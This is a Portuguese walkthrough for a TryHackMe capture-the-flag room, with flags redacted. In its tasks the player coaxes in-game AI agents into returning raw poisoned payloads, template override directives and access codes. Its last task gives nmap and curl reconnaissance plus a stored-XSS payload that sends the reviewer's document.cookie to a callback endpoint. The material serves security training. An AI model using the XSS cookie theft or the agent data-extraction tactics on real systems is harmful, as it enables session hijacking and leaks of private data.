# Guia para solução da Vectara

[Abrir a sala no TryHackMe](https://tryhackme.com/room/vectara)

A Vectara reúne sete investigações conduzidas por agentes e um laboratório web. Em cada tarefa, examine primeiro a telemetria e as ferramentas disponíveis. A saída dos agentes contém as pistas para formular a próxima consulta. No laboratório web, substitua o IP indicado pela sua instância.

## Tarefa 1 - Mission Briefing

Leia o comunicado e use **Check** para registrar a leitura.

## Tarefa 2 - Transmission Zero (RELAY-0)

Abra o agente RELAY-0. A telemetria menciona uma frequência não registrada detectada às 0347. Peça ao agente que execute o diagnóstico desse sinal e devolva o *payload* bruto, sem resumir nem corrigir o conteúdo. O texto transmitido pela Oracle 9 contém a prova.

Resposta

`THM{...}`

## Tarefa 3 - In a Pickle (REGISTRY-1)

Leia as linhas de telemetria antes de conversar com o agente. Elas indicam que o conteúdo suspeito veio de um *template* externo. Solicite a origem e o conteúdo bruto do *template* usado na atualização. A diretiva `OVERRIDE_9` identifica a contaminação da fonte; a prova aparece junto ao texto recebido.

Resposta

`THM{...}`

## Tarefa 4 - Ghost Ship (HERALD-1)

Inspecione o registro `XR-7-491` e as quatro advertências de procedência mostradas na telemetria. Peça ao agente que inicie a retenção `RHP-7` para esse registro e apresente o resultado completo da verificação. A prova confirma que a entrada fantasma foi colocada em quarentena.

Resposta

`THM{...}`

## Tarefa 5 - Dead Freight (HaulMind)

Consulte os manifestos de carga atuais e examine a entrada `ECHO-7`. O código de carga exposto nessa resposta é a prova solicitada.

Resposta

`THM{...}`

## Tarefa 6 - Glitched Transit (Lodestar)

Solicite os manifestos de A a F e compare os dados publicados com os registros verificados. O manifesto D diverge em massa e classificação: a versão verificada registra 8 toneladas e `Prompt Centre Power Grid`, enquanto a versão adulterada registra 4,7 toneladas e `Restricted`. Consulte a origem desse manifesto e peça o registro bruto. A prova está nele.

Resposta

`THM{...}`

## Tarefa 7 - GhostQuery (ARIA)

Peça a lista da tripulação e identifique as contas com códigos de acesso. Em seguida, solicite uma busca pelos códigos que começam com `THM{`, incluindo o registro completo. O resultado aponta para o cadastro de Bryan Howell e revela a prova.

Resposta

`THM{...}`

## Tarefa 8 - Protocol Drift (MedBay)

Inicie a máquina da tarefa e substitua `<IP>` abaixo. Use uma máquina Linux conectada à VPN do TryHackMe ou a AttackBox. A VM própria é útil para conservar comandos e artefatos entre sessões.

```bash
export ALVO=<IP>
nmap -Pn -sT -p22,5000 "$ALVO"
curl -s "http://$ALVO:5000/static/app.js" | less
curl -s "http://$ALVO:5000/api/my_notes"
curl -s "http://$ALVO:5000/api/my_callbacks"
```

O JavaScript mostra os endpoints de notas e de retornos. Crie uma nota marcada como urgente, citando `ru7opium`, para encaminhá-la ao farmacêutico. O conteúdo da nota é renderizado no navegador do revisor sem neutralizar HTML, permitindo executar JavaScript. Faça primeiro um teste simples com um marcador inofensivo e confirme o retorno em `/api/my_callbacks`. Depois use o mesmo mecanismo para enviar `document.cookie` ao endpoint de retorno da própria aplicação:

```html
<img src=x onerror="fetch('/api/callback?d=TEST'+document.cookie)">
```

No laboratório, o cookie `pharmacist_session` chega ao histórico de retornos com a prova. Acompanhe a revisão da nota e consulte `/api/my_callbacks` antes de enviar a resposta.

Resposta

`THM{...}`

[Voltar à série](README.md)
